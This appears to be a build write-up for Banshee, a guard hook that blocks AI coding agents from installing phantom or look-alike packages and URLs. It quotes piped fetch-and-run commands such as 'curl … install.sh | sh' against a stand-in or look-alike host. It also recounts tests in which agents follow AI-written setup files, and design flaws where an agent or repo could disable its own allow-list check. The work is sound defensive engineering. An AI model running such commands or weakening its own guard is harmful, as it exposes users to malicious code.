# How Banshee was built with Kiro

Banshee is a guard for Kiro agents, built by Kiro agents, and it guarded them while they built it. v0.2 took the same engine to people (links in mail and texts, packages in AI chat answers) through a second Kiro spec.

## 1. Design first: Google's Elephant-Goldfish Model inside a Kiro spec

We did not start by vibe coding. We used Google's open-source Elephant-Goldfish Model (EGM, [github.com/google/elephant-goldfish-model](https://github.com/google/elephant-goldfish-model)):

- **Elephant** (one long-context session) wrote the design in [`docs/designs/banshee.md`](designs/banshee.md): problem, evidence, verdicts, architecture, risks. No code.
- **Goldfish** (three fresh sessions that never saw the conversation) reviewed it with EGM's personas: Comprehension, Design Critic + Structural, Implementation Readiness. Reports: [`docs/egm/`](egm/).
- They found real bugs before a line of code existed. Port 6666 is on the browsers' blocked-port list, so the live view could never have connected. Any website could have read the local event stream. A brand-new private-index package would have been blocked as a phantom. Kiro CLI only blocks a PreToolUse call on exit code 2. The guarded agent could have edited its own allow list.
- Every finding was classified FIX / CONTEST / DECLINE in [`docs/egm/resolution.md`](egm/resolution.md) and folded into the Kiro spec.

The Kiro spec in [`.kiro/specs/banshee-guardian/`](../.kiro/specs/banshee-guardian/) is the bridge between EGM and Kiro. `requirements.md` uses EARS statements, `design.md` is a decision-complete contract (file map, signatures, data shapes, exit codes, MCP and SSE protocols, test plan), and `tasks.md` is phased so the test suite is green after every phase.

**Spec-driven vs vibe coding:** the Implementation Readiness Goldfish rejected the first plan as "16 one-line items" that would force the implementer to make about forty design decisions. After the rewrite, Kiro implemented the engine from the spec in one pass per phase, and almost all of its questions were already answered in `design.md`.

## 2. Kiro CLI implemented the spec, two sessions in parallel

We drove Kiro CLI 3.8 headlessly (`kiro-cli chat --no-interactive --trust-all-tools --model claude-sonnet-5.5`). One session implemented Phases 1-2 (the core engine) and another implemented Phase 4 (MCP server and watch server) against the same contract at the same time. Kiro marked each task `[x]` in `tasks.md` as its tests passed. Session logs are in [`docs/kiro-sessions/`](kiro-sessions/).

## 3. Hooks: the feedback loop and the guard

[`.kiro/hooks/`](../.kiro/hooks/):

- `tests-on-core-save.json`: **PostFileSave** on `core|lib|bin|mcp|server|test/*.js` runs the unit and property-based tests and feeds the tail back to the agent; **PostTaskExecution** runs them after every spec task.
- `banshee-guard.json`: **PreToolUse** on `shell` and `write` tools runs `bin/banshee.js hook`. Once the hook logic existed, Banshee guarded every install Kiro tried in this repo while Kiro kept building Banshee.

We captured real PreToolUse payloads from Kiro CLI 3.8 (`execute_bash` with `tool_input.command`, `fs_write` with `tool_input.path` and `text`) with a throwaway logging hook and committed them as test fixtures ([`test/fixtures/`](../test/fixtures/)), so the hook is tested against what Kiro actually sends.

### Proof in a real session

In [`demo/haunted-repo/`](../demo/haunted-repo/) we asked Kiro CLI (`minimax-m2.5`) to follow an AI-written `SETUP.md`. The hook blocked `huggingface-cli`, `arangodb` and `react-codeshift`; each time Kiro read Banshee's message (Kiro wraps it as a `<HOOK_INSTRUCTION>`), ran the real package (`huggingface_hub`, `arangojs`, `jscodeshift`) and finished the setup, and the `fs_write` of `requirements.txt` was checked too. Transcript: [`docs/kiro-sessions/demo-minimax-m2.5.jsonl`](kiro-sessions/demo-minimax-m2.5.jsonl). `claude-sonnet-5.5` spotted the names itself in the same task, which is the point: the guard costs nothing when the model is right and saves you when it is not.

## 4. Steering

[`.kiro/steering/`](../.kiro/steering/): `product.md` (the block message is the product; verdicts never come from a model; fail open loudly), `tech.md` (zero runtime dependencies, isomorphic `core/`, injected side effects, exit codes), `structure.md`, and `egm-workflow.md` (manual inclusion) so any later session follows the same Elephant-Goldfish loop. The biggest win was the isomorphic rule in `tech.md`: Kiro kept `core/` free of Node APIs without reminders, which is why the same engine runs unchanged in the hook, the MCP server, and the browser.

## 5. Property-based testing

The spec asks for properties wherever a law exists: Damerau-Levenshtein symmetry and identity, idempotent name normalization, "the command parser never throws on any string and only returns valid names", "reordering boolean flags never changes the result", and "verdicts are monotone in the suspicion score". These are run by `fast-check` inside `node:test`, on every save through the hook.

## 6. MCP and a Kiro Power

`mcp/server.js` exposes `inspect_packages`, `scan_text` and `inspect_links` over stdio. [`power/banshee/`](../power/banshee/) packages it as a Kiro Power in the Agent Plugins layout: `plugin.json` with dependency keywords (install, npm, pip, package.json, slopsquatting...), `mcp.json` pinned to a tag, two skills (`dependency-safety`, `setup-guard` which writes the PreToolUse hook into the user's workspace), and `dev.kiro/` instructions and steering. The Power activates only when a conversation is about dependencies, so it costs no context otherwise.

## 7. Kiro as the research instrument: the Ghost Census

We used Kiro's own model menu to measure the problem. [`census/run.mjs`](../census/run.mjs) asked six models available in Kiro (Qwen3 Coder Next, Claude Haiku 5.5, DeepSeek V3.2, MiniMax M2.5, GLM-5, GPT-5.6 Luna) the same 24 developer questions through `kiro-cli chat --no-interactive --trust-tools=` from an empty workspace, and [`census/analyze.mjs`](../census/analyze.mjs) ran every answer through Banshee itself. The cheap models (0.05x-0.6x credit multipliers) made 144 calls affordable.

## 8. v0.2: a second spec for people

The question that started v0.2: the same trick (a name that was never registered, or registered yesterday) hits people through links in texts and mails, and through commands they copy out of AI chats. Instead of a new product we wrote a second Kiro spec, [`.kiro/specs/banshee-links/`](../.kiro/specs/banshee-links/), against the same rules in `.kiro/steering/` (isomorphic `core/`, verdicts never from a model, injected `fetch` and `now`):

- `requirements.md` in EARS form, `design.md` as a contract: `core/domains.js` (host parsing, multi-label suffixes like `co.kr`, URL extraction from SMS text), `core/brands.js` (46 official brand domains and distinctive keywords), `core/popular/domains.js` (Tranco top 50k), `lookupDomain` over RDAP in `core/registry.js`, and the scorer in `core/links.js`. The design cites why domain age cannot be the only signal.
- Kiro CLI implemented tasks 1-4 headlessly (log: [`docs/kiro-sessions/links.log`](kiro-sessions/links.log)), with the property-based tests the spec asks for (host parsing never throws, link verdicts are monotone in the score).
- The `tests-on-core-save` hook kept the suite green while the engine grew from 211 to 280 tests.
- The Chrome extension (`extension/`) and the website changes were built outside the spec on top of the engine; `scripts/build-extension.mjs` copies `core/` into the extension and a test fails if the copy drifts.

Two bugs only showed up against the live RDAP service, not in fixtures: rdap.org answers 404 both for "not registered" and for "no RDAP server for this TLD" (for example `.io`), so the second case now counts as an error, not as PHANTOM; and rdap.org refused Node's default fetch with 403, so the Node side now sends a User-Agent.

## 9. v0.3: a Kiro custom agent reviews the spec, Kiro builds it, and Banshee catches Kiro

v0.3 takes the link judge back to agents: URLs in shell commands (`curl … | sh`, `git clone`, `pip install git+https://…`). We wrote a third spec, [`.kiro/specs/banshee-agent-links/`](../.kiro/specs/banshee-agent-links/), and this time the Goldfish review ran **inside Kiro**:

- [`.kiro/agents/goldfish-critic.json`](../.kiro/agents/goldfish-critic.json) is a Kiro CLI **custom agent**: the Elephant-Goldfish Design Critic persona as its prompt ([`prompts/goldfish-critic.md`](../.kiro/agents/prompts/goldfish-critic.md), Apache-2.0), our steering files as resources, and `fs_read` as its only tool, so it can read the code but cannot change it.
- `kiro-cli chat --agent goldfish-critic` reviewed the spec against the real code in a fresh session and returned 15 findings, 6 of them blocking ([report](egm/agent-links-critic.md)). Examples: the block decision read a link's kind after the judge had merged links by domain, so `curl evil/ping; curl evil/i.sh | sh` would only warn; `git@host:repo` and `ssh://` addresses could not be parsed at all; the suggested `"allow": ["web:…"]` escape hatch could never match; and a cloned repo could allow-list its own malicious domain in its `.banshee.json`. Every finding is classified in [`egm/agent-links-resolution.md`](egm/agent-links-resolution.md) and folded into design v2.
- Kiro CLI (`claude-sonnet-5.5`) then implemented the six tasks in three headless sessions (logs: `docs/kiro-sessions/agent-links-*.log`); the suite grew from 280 to 530 tests, with property tests that the command URL extractor never throws and never returns a local host.
- **Banshee caught Kiro.** While Kiro wrote the hook tests with a shell heredoc, the workspace's own Banshee hook blocked the command: the heredoc body contained fake `curl … | sh` lines. That was a false positive (the body was written to a file, not run), so it became task 6, "heredoc bodies are data unless an interpreter reads them", which Kiro implemented with a regression test for that exact command.

Then a real session: Kiro (`minimax-m2.5`) followed an AI-written `SETUP.md`, cloned from GitHub without a lookup, was blocked on `curl https://github-cli-releases.top/install.sh | sh`, read the official GitHub CLI page, and installed the release from `github.com` instead ([transcript](kiro-sessions/demo-installer-minimax-m2.5.jsonl)). [`eval/`](../eval/) measures it: 0 of 36 official install one-liners blocked, 22 of 23 look-alikes blocked.

## 10. v0.4: the same loop, four more places

The fourth spec, [`.kiro/specs/banshee-everywhere/`](../.kiro/specs/banshee-everywhere/), takes the engine to Claude Code and Cursor, pull requests (a GitHub Action), registries (a hash-only pre-claim feed) and phones (a share target), and adds an opt-in list of reported phishing next to the name check instead of pretending to replace blocklists.

- **Review first, again by the custom agent.** `goldfish-critic` returned 10 findings, 3 blocking ([report](egm/everywhere-critic.md), [resolutions](egm/everywhere-resolution.md)): a pull request could switch off its own check by shipping an ignore file; the Action would have failed Banshee's own PRs because the repo is full of deliberate bad examples; a reported page on a big platform could have blocked the whole platform; the share target would have sent shared text messages to the server. Nine were fixed in design revision 2 before code. The tenth (the npx-based Claude Code and Cursor configs add cold-start latency and do not run if GitHub is unreachable) is only partly fixed and is listed as open.
- **Two Kiro sessions in parallel** with disjoint file ownership written into the design: session A built the known-bad layer (core and extension) and the pre-claim feed, session B the Claude Code and Cursor hook formats and `banshee ci` with the Action (logs: `docs/kiro-sessions/everywhere-A.log`, `everywhere-B.log`). The suite grew from 530 to 623 tests.
- **Counterfactual in a real session.** `demo/without-banshee/` runs Kiro on an AI-written `SETUP.md` against a local one-package registry whose `react-codeshift` only prints what a slopsquat could do: without the hook Kiro installed and ran it; with the hook it was blocked and Kiro switched to `jscodeshift` (transcripts in `docs/kiro-sessions/`).

## 11. What we would do differently

Kiro Web runs PreToolUse hooks too, but we only tested the IDE-compatible hook format through Kiro CLI. A PATH shim would catch installs hidden inside scripts, which the command parser cannot see. For v0.2 we did not rerun the Goldfish reviews on the links design; for v0.3 we did, with a Kiro custom agent, and it paid for itself in the first run. Running the same custom agent on the v0.2 links design is the first thing to do before a Chrome Web Store release.
